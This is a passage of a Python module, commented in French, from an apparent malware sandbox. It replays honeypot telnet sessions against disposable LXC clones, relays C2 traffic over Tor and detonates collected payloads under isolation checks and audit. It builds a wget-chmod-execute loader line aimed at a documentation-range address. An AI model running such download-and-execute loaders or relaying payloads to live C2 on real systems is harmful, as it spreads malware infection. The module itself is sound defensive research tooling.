# SPDX-License-Identifier: LicenseRef-CMSD-1.0
# Copyright (c) 2026 CyberMind — Gérald Kerma <devel@cybermind.fr>
# Source-Disclosed License — All rights reserved except as expressly granted.
# See LICENCE-CMSD-1.0.md for terms.

"""Orchestrateur d'un passage DeviceLab (#4637) : Generate → Attack → Observe → Destroy.

Une session du sas telnet est rejouée PAR LE RÉSEAU (br-devlab seulement) contre une victime LXC clonée d'un modèle.
Garanties portées ici (revues des tâches 3, 5 et 6) :
- échéance DURE : la victime est arrêtée et détruite à `clone.debut + DUREE_VIE_MAX` quoi qu'il arrive (redémarrages,
  exceptions, rejeu figé) par un veilleur ; la destruction est reprise (3 essais) dans un `finally` ;
- cible du rejeu = adresse de la victime sur br-devlab donnée par le Clone, jamais une entrée de l'utilisateur ;
- audit (verbes existants du ctl : devicelab_refus, devicelab_passage, devicelab_alerte) de chaque refus, de
  l'attaque, du passage, de l'échéance, de l'échec de la preuve d'isolement et des services qui ne lient pas.
Jamais de micrologiciel hors du LXC : tout passe par les verbes fixes de `sudo -n secubox-devicelabctl`.
"""
from __future__ import annotations

import fcntl
import hashlib
import ipaddress
import json
import os
import re
import secrets
import socket
import stat
import subprocess
import threading
import time
from pathlib import Path

from sas_banc import rejeu as rj
from sas_banc import traces
from sas_banc import zipae
from sas_banc.contacts import analyser_pcap, lire_c2_groupes
from sas_banc.diff import persistant

from sas_banc.traces import _CONNECT4

from . import autorise, c2, geste, modeles, rejeu_reseau, scenario
from .clone import MOTIF_ID, Chemins, Clone, ErreurDevicelab, ctl, ctl_flux, orphelins

__all__ = ["ErreurDevicelab", "passer", "passer_capture", "passer_rejeu", "passer_emule", "passer_detonation",
           "charge_collectee", "nettoyer", "audit", "est_tor", "MODELES"]

MODELES = Path("/etc/secubox/devicelab/modeles.d")
# Marqueur de banc (gk6) : la détonation d'une charge réelle n'est permise que là où ce fichier existe.
MARQUEUR_BANC = Path(os.environ.get("SBX_DEVICELAB_BANC", "/etc/secubox/devicelab/banc"))
# Décor du sas telnet (clé de sas_banc.rejeu.UNAME_DECOR) → arch d'un modèle. Un décor absent = arch_incompatible.
ARCH_DECOR = {"arm5": "arm", "arm6": "arm", "arm7": "arm", "armv7": "arm", "aarch64": "aarch64",
              "mips": "mips", "mipsel": "mipsel"}
PORT_TELNET = 23
ATTENTE_SERVICES = 60.0   # s, bornée aussi par la vie restante du clone
SONDE_DELAI = 1.0         # s par tentative de connexion
VEILLE_PAS = 0.2          # s entre deux contrôles de l'échéance
MAX_STRACE = 16 << 20
OBSERVATION_APRES_REJEU = 150.0  # s (#4655) : la charge servie s'exécute et contacte, avant le redémarrage
RESERVE_REDEMARRAGE = 120.0     # s de vie gardés pour le redémarrage et son observation
OBSERVATION_REDEMARRAGE = 10.0  # s de trace hôte après le redémarrage (services relancés, persistance exécutée)
# Capture vivante (#4650, mode 1) : SOCKS de Tor DÉDIÉ au relais C2 (seul port de boucle locale ouvert au puits par nft).
PORT_TOR = 9059
SOCKS_TOR = f"127.0.0.1:{PORT_TOR}"
TOR_DELAI = 30.0          # s : un Tor qui (ré)amorce répond tard (constaté sur gk6 : > 10 s après rechargement)
# Phrase FIXE du rapport quand le C2 n'a rien dit (aucun segment ⬇️ d'origine relais) : aucun scénario n'est fabriqué.
C2_MUET = "C2 muet : aucun dialogue relayé, aucun scénario produit."
# Rejeu simulé (#4650, mode 2) : phrases FIXES (jamais de texte d'attaquant), codes de comparaison fermés.
REJEU_SANS_SCENARIO = "Aucun scénario capturé pour ce modèle : une capture vivante d'abord (ou le simulateur « rien »)."
REJEU_DESTINATION_REFUSEE = "Destination du scénario refusée (privée ou réservée) : rejeu impossible."
REJEU_INVALIDE = "Rejeu invalide : trafic Tor ou sortie mesurés (ou compteurs illisibles), aucune comparaison."
REJEU_SANS_SOURCE = "Passage source inconnu (métadonnée absente du scénario) : aucune comparaison."
REJEU_SOURCE_ILLISIBLE = "Rapport du passage source illisible : aucune comparaison."
# Racine des scénarios = `-etat` du puits (secubox-devicelab-puits.service) : le puits lit scenarios/… relatif à elle.
RACINE_SCENARIOS = scenario.RACINE
COMPARAISONS = ("identique", "different", "indecidable")
# C2 émulé (#4650, mode 3) : une commande `observee` par geste, injectée par le puits sur le canal de la victime.
FICHIER_INJECTION = "c2-injecter.json"  # requête lue (O_NOFOLLOW, ≤ 4 Kio) et consommée une fois par le puits
FENETRE_EMULE = 60.0       # s d'observation après une commande (= fenêtre de corrélation de c2.ordre_attaque)
FIN_GESTES = "fin"         # rendu par le guichet de gestes : plus aucune commande, le passage se termine
EMULE_PARAMS = ("cible", "port", "duree")  # ensemble FERMÉ de paramètres typés, dans cet ordre sur le fil
EMULE_DUREE_MAX = 60
_ID_COMMANDE = re.compile(r"[a-z0-9_]{1,32}")  # = grammaire._ID, seule forme admise par `c2-emuler ID COMMANDE`
_IPV4_JETON = re.compile(r"[0-9.]*[0-9]\.[0-9.]*[0-9][0-9.]*")
_IPV6_JETON = re.compile(r"[0-9A-Fa-f]*:[0-9A-Fa-f]*:")
_ENTIER_JETON = re.compile(r"(?<![0-9.])[0-9]{8,}(?![0-9.])")
_HEX_JETON = re.compile(r"0[xX][0-9A-Fa-f]+")
_NOM_HOTE = re.compile(r"[A-Za-z0-9-]+(?:\.[A-Za-z0-9-]+)*\.[A-Za-z]{2,}")
_RAPPORT_SOURCE_MAX = 16 << 20
_LIRE = os.O_RDONLY | os.O_NOFOLLOW | os.O_CLOEXEC
_ECHANGES_MAX = 64
_ECHANGE_OCTETS = 4 << 20
_FLUX_OCTETS = 16 << 20


def est_tor(port: int = PORT_TOR, delai: float = TOR_DELAI) -> bool:
    """Preuve que 127.0.0.1:`port` est le SocksPort de Tor (même sonde que `estTor` du puits, relais_tor.go) : à une
    requête HTTP, Tor répond « Tor is not an HTTP Proxy ». Un autre mandataire local (ssh -D…) sortirait en clair :
    faux. Toute erreur : faux (jamais de repli)."""
    try:
        with socket.create_connection(("127.0.0.1", port), timeout=delai) as s:
            s.settimeout(delai)
            s.sendall(b"GET / HTTP/1.0\r\n\r\n")
            vu = b""
            while len(vu) < 4096:
                b = s.recv(512)
                if not b:
                    break
                vu += b
                if b"Tor is not an HTTP Proxy" in vu:
                    return True
    except OSError:
        return False
    return False


def audit(evenement: str, ident: str, raison: str) -> None:
    """Audit root append-only par le ctl (evenement ∈ devicelab_refus|devicelab_passage|devicelab_alerte)."""
    ctl("audit", evenement, ident or "-", raison, delai=15)


def nettoyer(c: Chemins) -> list[str]:
    """Restes d'un passage interrompu : clones orphelins arrêtés et détruits, identifiant courant effacé."""
    vus = orphelins(c)
    for nom in vus:
        cl = Clone(c, nom)
        cl.arreter()
        cl.detruire()
    try:
        c.passage_courant.unlink()
    except FileNotFoundError:
        pass
    _retirer_injection(c)  # requête d'émulation d'un passage interrompu : jamais rejouée au suivant
    try:  # geste d'émulation d'un passage interrompu : jamais rendu au suivant (lié à l'identifiant de toute façon)
        os.unlink(c.run / geste.GESTE)
    except FileNotFoundError:
        pass
    for reste in [*c.run.glob(".c2-demande.json.pris.*"), *c.run.glob(f".{geste.GESTE}.pris.*")]:  # consommation interrompue (SIGKILL entre rename et unlink)
        try:
            reste.unlink()
        except OSError:
            pass
    return vus


def _ecrire_atomique(chemin: Path, texte: str, mode: int = 0o640) -> None:
    tmp = chemin.with_name(f".{chemin.name}.{os.getpid()}.tmp")
    fd = os.open(tmp, os.O_WRONLY | os.O_CREAT | os.O_TRUNC | os.O_NOFOLLOW, mode)
    os.fchmod(fd, mode)  # mode exact, quel que soit l'umask (0640 : jamais lisible par tous)
    with os.fdopen(fd, "w") as f:
        f.write(texte)
    os.replace(tmp, chemin)


def _ecrire_rapport(dossier: Path, rapport: dict) -> None:
    from .rapport import ecrire  # rapport figé : format, niveaux, compteurs ; en clair, 0640 (masquage au service)
    ecrire(dossier, rapport)


def _identifiants_session(session: Path, defauts: list[str]) -> bool | None:
    """OBSERVATION INFORMATIVE du leurre (jamais une preuve, ne monte aucun niveau) : True si la session porte une identification ACCEPTÉE par le leurre dont le couple fait partie de la
    liste par défaut du modèle. None sans source (pas de liste, session illisible, aucun identifiant consigné) ;
    False seulement si les deux sources existent et ne concordent pas."""
    if not defauts:
        return None
    try:
        brut = Path(session).read_bytes()[: rj.SESSION_MAX]
    except OSError:
        return None
    vus = set()
    for ligne in brut.decode("utf-8", "replace").splitlines():
        try:
            e = json.loads(ligne)
        except ValueError:
            continue
        if isinstance(e, dict) and e.get("type") == "login" and e.get("accepte") is True \
                and isinstance(e.get("utilisateur"), str) and isinstance(e.get("mot_de_passe"), str):
            vus.add(f"{e['utilisateur']}:{e['mot_de_passe']}")
    if not vus:
        return None
    return bool(vus & set(defauts))


def _port_ouvert(adresse: str, port: int) -> bool:
    try:
        with socket.create_connection((adresse, port), timeout=SONDE_DELAI):
            return True
    except OSError:
        return False


def _attendre_services(clone: Clone, ports: list[int], veille: "_Veilleur") -> bool:
    fin = time.monotonic() + min(ATTENTE_SERVICES, max(0.0, clone.restant()))
    reste = list(ports)
    while True:
        veille.verifier()
        reste = [p for p in reste if not _port_ouvert(clone.adresse, p)]
        if not reste:
            return True
        if time.monotonic() >= fin:
            return False
        time.sleep(0.5)


class _Veilleur:
    """Échéance dure : à `clone.debut + DUREE_VIE_MAX`, arrête et détruit la victime, même si le fil principal est
    bloqué (rejeu figé). Les verbes passent par `clone.verrou` (partagé avec le fil principal) ; un échec de
    destruction n'est jamais mis en cache : le `finally` réessaie (_detruire_avec_reprises)."""

    def __init__(self, clone: Clone, ident: str, tueurs: list):
        self.clone, self.ident, self.tueurs = clone, ident, tueurs
        self.fin = threading.Event()
        self.echue = False
        self.fil = threading.Thread(target=self._veiller, daemon=True)

    def lancer(self) -> None:
        self.fil.start()

    def _veiller(self) -> None:
        while not self.fin.wait(VEILLE_PAS):
            if self.clone.echu():
                self.echue = True
                audit("devicelab_alerte", self.ident, "duree_max")
                for p in self.tueurs:
                    _tuer(p)
                with self.clone.verrou:
                    self.clone.arreter()
                    self.clone.detruire()
                return

    def verifier(self) -> None:
        if self.echue or self.clone.echu():
            self.echue = True
            raise ErreurDevicelab("duree_max")

    def arreter(self) -> None:
        self.fin.set()
        if self.fil.is_alive():
            self.fil.join(150)


DESTRUCTION_ESSAIS = 3
DESTRUCTION_PAUSE = 1.0  # s, doublée à chaque essai


def _detruire_avec_reprises(clone: Clone, ident: str) -> bool:
    for i in range(DESTRUCTION_ESSAIS):
        if clone.detruit:
            return True
        with clone.verrou:
            clone.arreter()
            if clone.detruire():
                return True
        if i + 1 < DESTRUCTION_ESSAIS:
            time.sleep(DESTRUCTION_PAUSE * 2 ** i)
    audit("devicelab_alerte", ident, "destruction_echouee")
    return False


_ACCES = re.compile(r"\b(?:open|openat|openat2|execve|execveat|creat)\(")


def _vu_dans_trace(texte: str, chemin: str) -> bool:
    """Chemin ouvert ou exécuté dans une trace strace hôte (argument entre guillemets)."""
    cite = '"' + chemin + '"'
    return any(cite in ligne and _ACCES.search(ligne) for ligne in texte.splitlines())


def _persistance(avant: list[dict], apres: list[dict], trace: str | None) -> list[dict]:
    """Fichiers CRÉÉS par l'attaque (absents du relevé d'avant), sur un chemin persistant, présents après le
    redémarrage. `persistance_prouvee` seulement si une trace d'après redémarrage existe (vrai si le fichier y est
    ouvert ou exécuté) ; sans trace : `survit` seul, jamais de preuve affirmée."""
    vus = {(f.get("chemin"), f.get("sha256")) for f in avant}
    out = []
    for f in apres:
        ch = str(f.get("chemin") or "")
        if not persistant(ch) or (f.get("chemin"), f.get("sha256")) in vus:
            continue
        e = dict(f, survit=True)
        if trace:
            e["persistance_prouvee"] = _vu_dans_trace(trace, ch)
        out.append(e)
    return out


def _tracer(clone: Clone, cible: Path, tueurs: list) -> tuple[subprocess.Popen, threading.Thread]:
    with clone.verrou:
        clone._vivant()
        t = ctl_flux("tracer", clone.nom, stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, stderr=subprocess.PIPE)
    tueurs.append(t)
    d = threading.Thread(target=_drainer, args=(t.stderr, cible, MAX_STRACE), daemon=True)
    d.start()
    return t, d


def _tuer(p: subprocess.Popen | None) -> None:
    if p is None or p.poll() is not None:
        return
    try:
        p.terminate()
        p.wait(5)
    except (OSError, subprocess.TimeoutExpired):
        try:
            p.kill()
        except OSError:
            pass


def _drainer(source, cible: Path, limite: int) -> None:
    with open(cible, "wb") as f:
        total = 0
        for bloc in iter(lambda: source.read(65536), b""):
            if total < limite:
                f.write(bloc[: limite - total])
            total += len(bloc)


def _verifier_duree(duree, modele: modeles.Modele) -> int:
    d = modele.duree if duree is None else duree
    if isinstance(d, bool) or not isinstance(d, int) or not 1 <= d <= modeles.DUREE_PLAFOND:
        audit("devicelab_refus", "-", "duree_invalide")
        raise ErreurDevicelab("duree_invalide")
    return d


def passer(modele_nom: str, session: Path, duree: int | None = None, chemins: Chemins | None = None,
           repertoire_modeles: Path | None = None) -> Path:
    """Rejoue `session` contre une victime du modèle `modele_nom` ; renvoie le dossier du passage."""
    c = chemins or Chemins()
    modele, info, duree = _preparer(modele_nom, session, duree, repertoire_modeles)
    c.run.mkdir(parents=True, exist_ok=True)
    fd = os.open(c.verrou, os.O_RDWR | os.O_CREAT | os.O_NOFOLLOW, 0o600)
    try:
        _verrouiller(fd)
        _purger_c2(c)
        nettoyer(c)
        _preuve_isolement(c, "-")
        return _passer_verrouille(c, modele, info, duree, Path(session))
    finally:
        os.close(fd)


def _verrouiller(fd: int) -> None:
    try:
        fcntl.flock(fd, fcntl.LOCK_EX | fcntl.LOCK_NB)
    except BlockingIOError:
        raise ErreurDevicelab("passage_en_cours") from None


def _purger_c2(c: Chemins) -> None:
    """Début de TOUT passage, sous le verrou, avant tout le reste : un passage tué (SIGKILL) a pu laisser le relais armé
    (c2_canal, c2.json actif, autorisation root). Réglage remis à « rien » (relais inactif), puis `c2-purger` root
    (jeu vidé, toutes les autorisations et c2.json retirés). Un échec annule le passage."""
    ok = True
    try:
        c2.ecrire_reglage(c.run, "rien")
    except Exception:  # noqa: BLE001 — la purge root est tentée quoi qu'il arrive
        ok = False
    if ctl("c2-purger", "debut_passage", delai=30).returncode != 0:
        ok = False
    if not ok:
        audit("devicelab_refus", "-", "c2_purge")
        raise ErreurDevicelab("c2_purge")


def _preuve_isolement(c: Chemins, ident: str) -> None:
    if not c.puits_pret.exists() or ctl("preuve", delai=30).returncode != 0:
        audit("devicelab_refus", ident, "preuve_isolement")
        raise ErreurDevicelab("preuve_isolement")


def _preparer(modele_nom: str, session: Path, duree, repertoire_modeles: Path | None):
    tous = modeles.charger(repertoire_modeles or MODELES)
    modele = tous.get(modele_nom)
    if modele is None:
        audit("devicelab_refus", "-", "modele_inconnu")
        raise ErreurDevicelab("modele_inconnu")
    duree = _verifier_duree(duree, modele)
    try:
        info = rj.lire_session(Path(session))
    except (OSError, ValueError):
        audit("devicelab_refus", "-", "session_invalide")
        raise ErreurDevicelab("session_invalide") from None
    decor = info.get("decor")
    if not isinstance(decor, str) or ARCH_DECOR.get(decor) != modele.arch:
        audit("devicelab_refus", "-", "arch_incompatible")  # avant tout clone
        raise ErreurDevicelab("arch_incompatible")
    return modele, info, duree


def _desarmer(c: Chemins, ident: str, raison: str) -> bool:
    """Relais coupé : c2.json sans relais (puits : plus aucune connexion relayée), puis `c2-desarmer` (c2_canal vidé,
    autorisation root retirée, audit). Idempotent : appelé même si l'armement n'a jamais eu lieu. Chaque étape est
    tentée même si l'autre échoue ; un échec est audité en alerte."""
    ok = True
    try:
        c2.ecrire_reglage(c.run, "rien")
    except Exception:  # noqa: BLE001 — le désarmement nft doit être tenté quoi qu'il arrive
        ok = False
    if ctl("c2-desarmer", ident, raison, delai=30).returncode != 0:
        ok = False
    if not ok:
        audit("devicelab_alerte", ident, "c2_desarmement_echoue")
    return ok


class _Coupeur:
    """Geste « couper » du propriétaire (#4650, POST /c2/couper → c2-coupe.json lié à l'identifiant) : relevé toutes
    les VEILLE_PAS s pendant le passage ; à la première coupure, `_desarmer(…, "proprietaire")` (c2.json sans relais,
    `c2-desarmer` root audité). Rien ne réarme ensuite (`_passer_verrouille` relit `geste.coupe`)."""

    def __init__(self, c: Chemins, ident: str):
        self.c, self.ident = c, ident
        self.coupe = False
        self.fin = threading.Event()
        self.fil = threading.Thread(target=self._veiller, daemon=True)

    def __enter__(self):
        self.fil.start()
        return self

    def _veiller(self) -> None:
        while not self.fin.wait(VEILLE_PAS):
            if geste.coupe(self.c.run, self.ident):
                self.coupe = True
                _desarmer(self.c, self.ident, "proprietaire")
                return

    def __exit__(self, *exc) -> None:
        self.fin.set()
        self.fil.join(60)


def _refuser_si_coupe(c: Chemins, ident: str) -> None:
    """Coupé alors qu'il n'était qu'armé : le passage ne s'arme jamais (refus audité)."""
    if geste.coupe(c.run, ident):
        audit("devicelab_refus", ident, "coupe_proprietaire")
        raise ErreurDevicelab("coupe_proprietaire")


def passer_capture(modele_nom: str, session: Path, ident: str, duree: int | None = None,
                   chemins: Chemins | None = None, repertoire_modeles: Path | None = None,
                   preuve_tor=est_tor, empreinte: str | None = None) -> Path:
    """Capture vivante (#4650, mode 1) du passage `ident` demandé par un administrateur (`autorise.poser`).

    Ordre (le relais n'est JAMAIS armé avant les deux preuves) : verrou (un passage à la fois), preuve d'isolement,
    preuve Tor (`preuve_tor`, SocksPort 9059), consommation de la demande (usage unique, liée à `ident`, 15 min ;
    auditée), puis seulement `c2-armer … relais` (root : c2_canal = destination, compteurs et quota remis à
    zéro, autorisation root de relais c2-autorise-ID.json, la seule que le puits accepte) et c2.json `relais.actif`. `c2-desarmer` dans le `finally`, sur TOUS les chemins."""
    if not isinstance(ident, str) or not MOTIF_ID.fullmatch(ident):
        audit("devicelab_refus", "-", "passage_invalide")
        raise ErreurDevicelab("passage_invalide")
    c = chemins or Chemins()
    modele, info, duree = _preparer(modele_nom, session, duree, repertoire_modeles)
    if empreinte is None:
        empreinte = _empreinte_session(Path(session))
    c.run.mkdir(parents=True, exist_ok=True)
    fd = os.open(c.verrou, os.O_RDWR | os.O_CREAT | os.O_NOFOLLOW, 0o600)
    try:
        _verrouiller(fd)  # avant le try : un passage concurrent ne doit pas être désarmé par ce refus
        raison = "refus"
        try:
            _purger_c2(c)
            nettoyer(c)
            _preuve_isolement(c, ident)
            if not preuve_tor():
                audit("devicelab_refus", ident, "preuve_tor")
                raise ErreurDevicelab("preuve_tor")
            _refuser_si_coupe(c, ident)
            try:
                a = autorise.consommer(c.run, ident)
            except ErreurDevicelab as e:
                audit("devicelab_refus", ident, e.raison)
                raise
            audit("devicelab_passage", ident, "c2_autorisation_consommee")
            dest = a["destination"]
            if ctl("c2-armer", ident, dest, "relais", delai=30).returncode != 0:
                audit("devicelab_refus", ident, "c2_armement")
                raise ErreurDevicelab("c2_armement")
            c2.ecrire_reglage(c.run, "rien", relais={"actif": True, "destination": dest, "socks": SOCKS_TOR,
                                                     "connexions": 1})
            raison = "erreur"
            with _Coupeur(c, ident) as coupeur:
                dossier = _passer_verrouille(c, modele, info, duree, Path(session), ident=ident, c2_dest=dest,
                                             empreinte=empreinte)
            raison = "proprietaire" if coupeur.coupe else "fin_passage"
            return dossier
        finally:
            _desarmer(c, ident, raison)
    finally:
        os.close(fd)


def _empreinte_session(session: Path) -> str:
    """Empreinte de la session rejouée (nom du scénario) : 16 premiers chiffres hexadécimaux de son SHA-256."""
    h = hashlib.sha256()
    try:
        with open(session, "rb") as f:
            h.update(f.read(rj.SESSION_MAX))
    except OSError:
        return "session-illisible"
    return "s-" + h.hexdigest()[:16]


def _lire_borne(dirfd: int, nom: str, maxi: int) -> bytes | None:
    try:
        fd = os.open(nom, _LIRE, dir_fd=dirfd)
    except OSError:
        return None
    try:
        return os.read(fd, maxi + 1)[:maxi]
    finally:
        os.close(fd)


def _echanges(dossier: Path) -> list[dict]:
    """.echange.json du passage (c2/), lus bornés sans suivre de lien, avec la clé `fichier` (relative au passage)."""
    try:
        dfd = os.open(dossier / "c2", _LIRE | os.O_DIRECTORY)
    except OSError:
        return []
    out = []
    try:
        for nom in sorted(n for n in os.listdir(dfd) if n.endswith(".echange.json"))[:_ECHANGES_MAX]:
            brut = _lire_borne(dfd, nom, _ECHANGE_OCTETS)
            try:
                e = json.loads(brut) if brut else None
            except ValueError:
                e = None
            if isinstance(e, dict):
                e["fichier"] = "c2/" + nom
                out.append(e)
    finally:
        os.close(dfd)
    return out


def _flux(dossier: Path) -> list | None:
    try:
        dfd = os.open(dossier, _LIRE | os.O_DIRECTORY)
    except OSError:
        return None
    try:
        brut = _lire_borne(dfd, "flux.jsonl", _FLUX_OCTETS)
    finally:
        os.close(dfd)
    if brut is None:
        return []  # aucun flux journalisé
    out = []
    for ligne in brut.decode("utf-8", "replace").splitlines():
        try:
            out.append(json.loads(ligne))
        except ValueError:
            continue
    return out


def _relaye_par_c2(e: dict) -> bool:
    """Échange relayé par Tor où le VRAI C2 a parlé (au moins un segment d'origine relais)."""
    segs = e.get("segments")
    return e.get("mode") == "relais_tor" and e.get("relais") == "ok" and isinstance(segs, list) and \
        any(isinstance(s, dict) and s.get("origine") == "relais" for s in segs)


def _rappel_c2(trace: str, dest: str, persistants: list[str]) -> bool:
    """Preuve forte d'infection persistante : dans la trace d'APRÈS redémarrage, un processus issu de l'exécution d'un
    fichier persistant prouvé (execve de ce chemin, lui ou un descendant) se connecte à la destination du canal C2."""
    if not trace or not persistants:
        return False
    ip, _, port = dest.rpartition(":")
    tr = c2._Trace(trace)
    racines = []
    for a in tr.appels:
        if a["appel"] in ("execve", "execveat") and (a["reste"].split(",", 1)[0].strip('"') in persistants) and \
                (_RESULTAT_OK.search(a["reste"]) or not _RESULTAT_ANY.search(a["reste"])):
            racines.append((a["pid"], a["ts"], tr.naissance(a["pid"], a["ts"])[0]))
    for a in tr.appels:
        if a["appel"] != "connect":
            continue
        m = _CONNECT4.search(a["reste"])
        if not m or m.group(2) != ip or m.group(1) != port:
            continue
        if any(a["ts"] >= ts and tr.descend(a["pid"], a["ts"], pid, nais) for pid, ts, nais in racines):
            return True
    return False


_RESULTAT_OK = re.compile(r"\)\s*=\s*0\b")
_RESULTAT_ANY = re.compile(r"\)\s*=\s*-?\d+")


# Catalogue du passage (#4655) : charges que la session fait télécharger (URL des commandes) et que le banc a déjà
# relayées ; le ctl root ne copie que la charge relayée de ce même hôte, port et nom, de la même taille.
_URL_CHARGE = re.compile(r"\b(https?|ftp)://([A-Za-z0-9](?:[A-Za-z0-9.-]{0,251}[A-Za-z0-9])?)(?::([0-9]{1,5}))?/([^\s;|&'\"<>`()]{0,1024})")
_PORT_SCHEMA = {"http": 80, "https": 443, "ftp": 21}
CATALOGUE_TIRE_MAX = 5


def _charges_de_session(info: dict) -> list[tuple[str, int, str]]:
    vus: list[tuple[str, int, str]] = []
    for c in info.get("commandes") or []:
        cmd = c.get("commande") if isinstance(c, dict) else None
        if not isinstance(cmd, str):
            continue
        for schema, hote, port, chemin in _URL_CHARGE.findall(cmd):
            nom = chemin.split("?", 1)[0].split("#", 1)[0].rsplit("/", 1)[-1]
            p = int(port) if port else _PORT_SCHEMA[schema]
            if not re.fullmatch(r"[A-Za-z0-9][A-Za-z0-9._-]{0,63}", nom) or ".." in nom or not 1 <= p <= 65535:
                continue
            if (hote, p, nom) not in vus:
                vus.append((hote, p, nom))
    return vus[:CATALOGUE_TIRE_MAX]


BANC_PASSAGES = Path(os.environ.get("SBX_SAS_BANC_PASSAGES", "/var/lib/secubox-sas-banc/passages"))
CHARGE_COLLECTEE_MAX = 20 << 20
_RE_SHA = re.compile(r"[0-9a-f]{64}")


def charge_collectee(sha: str, banc: Path | None = None) -> bytes | None:
    """#4666 Partie C : octets BRUTS d'une charge COLLECTÉE (charges/<sha>.zip du banc, WinZip-AES « infected »,
    entrée nommée <sha>), par son sha256. Parcourt les passages du banc (bornés 400, 20 Mio/charge), déchiffre via
    sas_banc.zipae, REVÉRIFIE le sha du contenu brut. Rien si introuvable / trop gros / sha non concordant. Aucune
    exécution ici : les octets sont seulement rendus (le ctl root les posera dans le catalogue hors-ligne du clone)."""
    if not _RE_SHA.fullmatch(sha or ""):
        return None
    base = banc or BANC_PASSAGES
    try:
        ids = sorted((n for n in os.listdir(base) if len(n) == 23), reverse=True)[:400]
    except OSError:
        return None
    for n in ids:
        f = base / n / "charges" / (sha + ".zip")
        try:
            st = os.lstat(f)
            if not stat.S_ISREG(st.st_mode) or st.st_size > CHARGE_COLLECTEE_MAX + (1 << 16):
                continue
            donnees = f.read_bytes()
        except OSError:
            continue
        try:
            _, brut = zipae.lire(donnees)
        except (zipae.ZipInvalide, ValueError, OSError):
            continue
        if len(brut) <= CHARGE_COLLECTEE_MAX and hashlib.sha256(brut).hexdigest() == sha:
            return brut
    return None


def _tirer_catalogue(info: dict, ident: str) -> list[dict]:
    """Jamais bloquant : une charge absente du banc laisse le puits répondre comme avant (relais ou refus)."""
    res = []
    for hote, port, nom in _charges_de_session(info):
        try:
            r = ctl("catalogue-tirer", ident, hote, str(port), nom, delai=60)
        except (OSError, subprocess.SubprocessError):
            continue
        sha = (r.stdout or "").strip() if r.returncode == 0 else ""
        if re.fullmatch(r"[0-9a-f]{64}", sha):
            res.append({"nom": nom, "port": port, "sha256": sha})
    return res


def _duree_observation(rapport: dict, clone) -> float:
    """Session tenue après le rejeu si une charge du catalogue a été posée (#4655) : la chaîne du chargeur
    (téléchargement puis exécution) va au bout et la charge contacte, sous la vie restante du clone (réserve gardée
    pour le redémarrage). Sans charge : 0 (lot 1 inchangé)."""
    if not rapport.get("catalogue"):
        return 0.0
    return max(0.0, min(OBSERVATION_APRES_REJEU, clone.restant() - RESERVE_REDEMARRAGE))


# ---------- détonation d'une charge collectée (#4666, Partie C) : boucle LOCALE fermée, gk6 uniquement ----------
def _decor_pour_arch(arch: str) -> str | None:
    """Un décor de session (clé de ARCH_DECOR) dont l'arch == `arch` ; None si aucune (modèle d'arch non détonable)."""
    for decor, a in ARCH_DECOR.items():
        if a == arch:
            return decor
    return None


def _nom_detonation(sha: str) -> str:
    """Nom de fichier déterministe de la charge dans le catalogue du clone (motif catalogue, ≤ 64), PARTAGÉ entre le
    chargeur synthétisé et le ctl root qui pose la charge."""
    return "sbxd-" + sha[:24]


def ecrire_session_detonation(session: Path, modele: modeles.Modele, nom: str) -> None:
    """Session JSONL synthétique : décor compatible + UNE commande chargeur (wget → chmod → exec de <nom>). L'hôte
    (TEST-NET-1, documentation) est intercepté par le puits, qui sert <nom> depuis le catalogue HORS-LIGNE du clone ;
    aucune sortie Internet. Refus `arch_incompatible` si le modèle n'a pas de décor correspondant."""
    decor = _decor_pour_arch(modele.arch)
    if decor is None:
        audit("devicelab_refus", "-", "arch_incompatible")
        raise ErreurDevicelab("arch_incompatible")
    t = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())
    loader = f"cd /tmp; wget http://192.0.2.1/{nom} -O {nom}; chmod +x {nom}; ./{nom}"
    lignes = [json.dumps({"type": "debut", "session": session.stem, "decor": decor, "t": t}),
              json.dumps({"type": "commande", "commande": loader, "t": t})]
    _ecrire_atomique(session, "\n".join(lignes) + "\n", 0o640)


def _poser_detonation(ident: str, sha: str, nom: str) -> bool:
    """Pose root de la charge collectée dans le catalogue hors-ligne du clone (ctl `detonation-poser`, gk6 only)."""
    try:
        return ctl("detonation-poser", ident, sha, nom, delai=60).returncode == 0
    except (OSError, subprocess.SubprocessError):
        return False


def passer_detonation(modele_nom: str, sha: str, ident: str | None = None, duree: int | None = None,
                      chemins: Chemins | None = None, repertoire_modeles: Path | None = None, poser=None) -> Path:
    """#4666 Partie C : détonation d'une charge COLLECTÉE (sha256) dans un clone du modèle choisi, en BOUCLE LOCALE
    fermée — puits en simulateur « rien » (C2 + répondeur DHT privé), AUCUN relais, aucune sortie Internet. Le ctl
    root pose la charge déchiffrée dans le catalogue hors-ligne du clone (`poser`), le chargeur synthétisé la
    télécharge et l'exécute, et on observe la chaîne. Même sûreté que les autres passages (verrou, preuve
    d'isolement, `_Coupeur`, échéance dure). gk6 uniquement (vérifié par le ctl root)."""
    if not _RE_SHA.fullmatch(sha or ""):
        audit("devicelab_refus", "-", "charge_invalide")
        raise ErreurDevicelab("charge_invalide")
    if not MARQUEUR_BANC.exists():
        # gk2 ne détone JAMAIS : refus précoce avant tout clone/chargeur (le ctl root garde aussi).
        audit("devicelab_refus", "-", "hors_banc")
        raise ErreurDevicelab("hors_banc")
    if ident is None:
        ident = time.strftime("%Y%m%d%H%M%S", time.gmtime()) + "-" + secrets.token_hex(4)
    if not isinstance(ident, str) or not MOTIF_ID.fullmatch(ident):
        audit("devicelab_refus", "-", "passage_invalide")
        raise ErreurDevicelab("passage_invalide")
    c = chemins or Chemins()
    nom = _nom_detonation(sha)
    session = c.run / ("detonation-" + ident + ".jsonl")
    c.run.mkdir(parents=True, exist_ok=True)
    fd = os.open(c.verrou, os.O_RDWR | os.O_CREAT | os.O_NOFOLLOW, 0o600)
    try:
        _verrouiller(fd)
        raison = "refus"
        try:
            _purger_c2(c)
            nettoyer(c)
            _preuve_isolement(c, ident)
            _refuser_si_coupe(c, ident)
            tous = modeles.charger(repertoire_modeles or MODELES)
            modele = tous.get(modele_nom)
            if modele is None:
                audit("devicelab_refus", ident, "modele_inconnu")
                raise ErreurDevicelab("modele_inconnu")
            ecrire_session_detonation(session, modele, nom)
            modele, info, duree = _preparer(modele_nom, session, duree, repertoire_modeles)
            c2.ecrire_reglage(c.run, "rien")  # boucle locale : simulateur C2 + répondeur DHT privé, aucun relais

            def poser_catalogue(ident_p: str, dossier: Path) -> list[dict]:
                return [{"nom": nom, "sha256": sha}] if (poser or _poser_detonation)(ident_p, sha, nom) else []

            audit("devicelab_passage", ident, "detonation")
